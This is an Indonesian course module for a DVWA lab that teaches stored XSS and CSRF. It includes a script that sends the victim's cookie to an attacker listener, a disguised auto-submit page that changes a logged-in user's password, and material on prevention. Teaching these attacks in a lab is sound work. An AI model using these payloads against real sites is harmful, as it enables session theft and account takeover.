# 🎭 Pertemuan 10: Web Application Security - XSS & CSRF

## Daftar Isi
0. [Setup Lab](#0-setup-lab)
1. [Apa itu Cross-Site Scripting (XSS)?](#1-apa-itu-cross-site-scripting-xss)
2. [Jenis-Jenis XSS](#2-jenis-jenis-xss)
3. [Hands-On: Stored XSS untuk Pencurian Cookie](#3-hands-on-stored-xss-untuk-pencurian-cookie)
4. [Apa itu Cross-Site Request Forgery (CSRF)?](#4-apa-itu-cross-site-request-forgery-csrf)
5. [Hands-On: CSRF Attack dengan Auto-Submit Form](#5-hands-on-csrf-attack-dengan-auto-submit-form)
6. [Deteksi dan Pencegahan](#6-deteksi-dan-pencegahan)
7. [Latihan Mandiri](#7-latihan-mandiri)

---

## 0. Setup Lab

Pertemuan ini memakai **lab yang sama dengan Pertemuan 9**. Kalau container belum jalan:

```bash
cd Network-Security-Course-Bank/Labs
docker compose -f docker-compose-p9.yml up -d
docker compose -f docker-compose-p9.yml ps
```

Kalau ini pertama kali lab dijalankan, ikuti langkah **"Create / Reset Database"** di `Pertemuan9.md` bagian 3 (Setup Lab) sebelum lanjut — tanpa langkah itu login DVWA akan selalu gagal.

Container attacker untuk pertemuan ini adalah `attacker-web` (sudah ada tools dari Pertemuan 9: `sqlmap`, `curl`, dll). Untuk lab ini kita hanya butuh browser + Python HTTP server, tidak perlu tool tambahan.

---

## 1. Apa itu Cross-Site Scripting (XSS)?

**Cross-Site Scripting (XSS)** adalah jenis kerentanan di mana penyerang memasukkan script jahat (biasanya JavaScript) ke dalam halaman web yang dilihat oleh pengguna lain. Script ini dijalankan di browser korban dengan kredibilitas situs tersebut.

---

## 2. Jenis-Jenis XSS

1. **Stored XSS (Persisten)**: Script jahat tersimpan permanen di server (misal: di kolom komentar, profil user).
2. **Reflected XSS (Non-Persisten)**: Script "dipantulkan" dari request HTTP (misal: via parameter pencarian di URL).
3. **DOM-based XSS**: Kerentanan terjadi di client-side code (JavaScript) yang memproses input pengguna secara tidak aman tanpa melibatkan server.

---

## 3. Hands-On: Stored XSS untuk Pencurian Cookie

### 3.1 Setup Target
1. Buka DVWA, login, set security ke **Low**.
2. Pilih menu **XSS (Stored)**.

### 3.2 Payload Dasar
Masukkan script berikut di kolom komentar:
```html
<script>alert('Terinfeksi XSS!')</script>
```

### 3.3 Pencurian Cookie
Tujuannya adalah mengirim `document.cookie` milik korban ke server penyerang.

1. **Di container `attacker-web`**: Jalankan listener sederhana.
```bash
docker compose -f ../Labs/docker-compose-p9.yml exec attacker-web bash
python3 -m http.server 8000
```
Biarkan terminal ini tetap terbuka (listener berjalan di foreground).

2. **Kirim Payload XSS**: Buka tab browser lain (simulasi "korban"), masuk ke DVWA → XSS (Stored) → masukkan payload ini di kolom komentar:
```html
<script>document.location='http://localhost:8000/steal?cookie=' + document.cookie;</script>
```
> Port 8000 sudah di-publish ke host lewat `docker-compose-p9.yml`, jadi `localhost:8000` dari browser host akan sampai ke listener di dalam container `attacker-web`.

3. **Lihat Log**: Di terminal `attacker-web`, akan muncul baris log request masuk berisi `PHPSESSID` korban, contoh:
```
172.20.0.1 - - [.../.../..] "GET /steal?cookie=PHPSESSID=abcdef123... HTTP/1.1" 404 -
```
Status `404` normal (karena endpoint `/steal` memang tidak ada) — yang penting cookie-nya sudah tercatat di log.

---

## 4. Apa itu Cross-Site Request Forgery (CSRF)?

**CSRF** adalah serangan yang memaksa pengguna yang sudah terautentikasi untuk melakukan tindakan yang tidak diinginkan pada aplikasi web tempat mereka saat ini masuk. CSRF menargetkan tindakan yang mengubah status, bukan pencurian data.

---

## 5. Hands-On: CSRF Attack dengan Auto-Submit Form

### 5.1 Skenario
Kita akan memaksa admin mengubah password mereka tanpa mereka sadari.

### 5.2 Analisis Request
Di DVWA menu **CSRF**, perhatikan URL saat mengubah password:
`http://localhost:8080/vulnerabilities/csrf/?password_new=hacked&password_conf=hacked&Change=Change`

### 5.3 Membuat Exploit Page
Buat file `csrf_attack.html` di komputer Anda sendiri (host, bukan di dalam container):

```html
<!-- csrf_attack.html -->
<html>
  <body onload="document.forms[0].submit()">
    <h1>Selamat! Anda memenangkan Hadiah!</h1>
    <form action="http://localhost:8080/vulnerabilities/csrf/" method="GET">
      <input type="hidden" name="password_new" value="rahasia123" />
      <input type="hidden" name="password_conf" value="rahasia123" />
      <input type="hidden" name="Change" value="Change" />
    </form>
  </body>
</html>
```

### 5.4 Eksekusi
1. Pastikan Anda sedang login di DVWA (`http://localhost:8080`) di tab browser yang sama.
2. Buka file `csrf_attack.html` tersebut langsung dari file explorer (double click), atau `file:///path/ke/csrf_attack.html`.
3. Form akan otomatis submit ke `localhost:8080` membawa session cookie Anda yang sedang login.
4. Cek: masuk ke DVWA → coba login ulang dengan password `rahasia123` → **berhasil**, membuktikan password sudah berubah tanpa Anda sadari.

---

## 6. Deteksi dan Pencegahan

### 6.1 Pencegahan XSS
1. **Output Encoding**: Ubah karakter khusus (`<`, `>`, `&`) menjadi HTML entities (`&lt;`, `&gt;`).
2. **Content Security Policy (CSP)**: Membatasi dari mana script boleh dimuat.
3. **HttpOnly Cookie**: Mencegah JavaScript mengakses cookie.

### 6.2 Pencegahan CSRF
1. **Anti-CSRF Tokens**: Token unik dan acak yang harus disertakan dalam setiap request sensitif.
2. **SameSite Cookie Attribute**: Membatasi pengiriman cookie pada cross-site requests.
3. **Verifikasi Referer/Origin Header**: Memastikan request berasal dari domain yang sama.

---

## 7. Latihan Mandiri

### Latihan 1: Reflected XSS
Coba menu **XSS (Reflected)**. Buatlah sebuah URL yang jika diklik orang lain akan memunculkan alert berisi nama mereka sendiri.

### Latihan 2: CSP Bypass
Baca artikel tentang bagaimana cara membypass Content Security Policy (CSP) yang lemah menggunakan teknik **JSONP callback**.

---

## 📚 Repository
GitHub: https://github.com/Muhammad-Ikhwan-Fathulloh/Network-Security-Course-Bank

Lab compose: `Labs/docker-compose-p9.yml` (sama dengan Pertemuan 9)
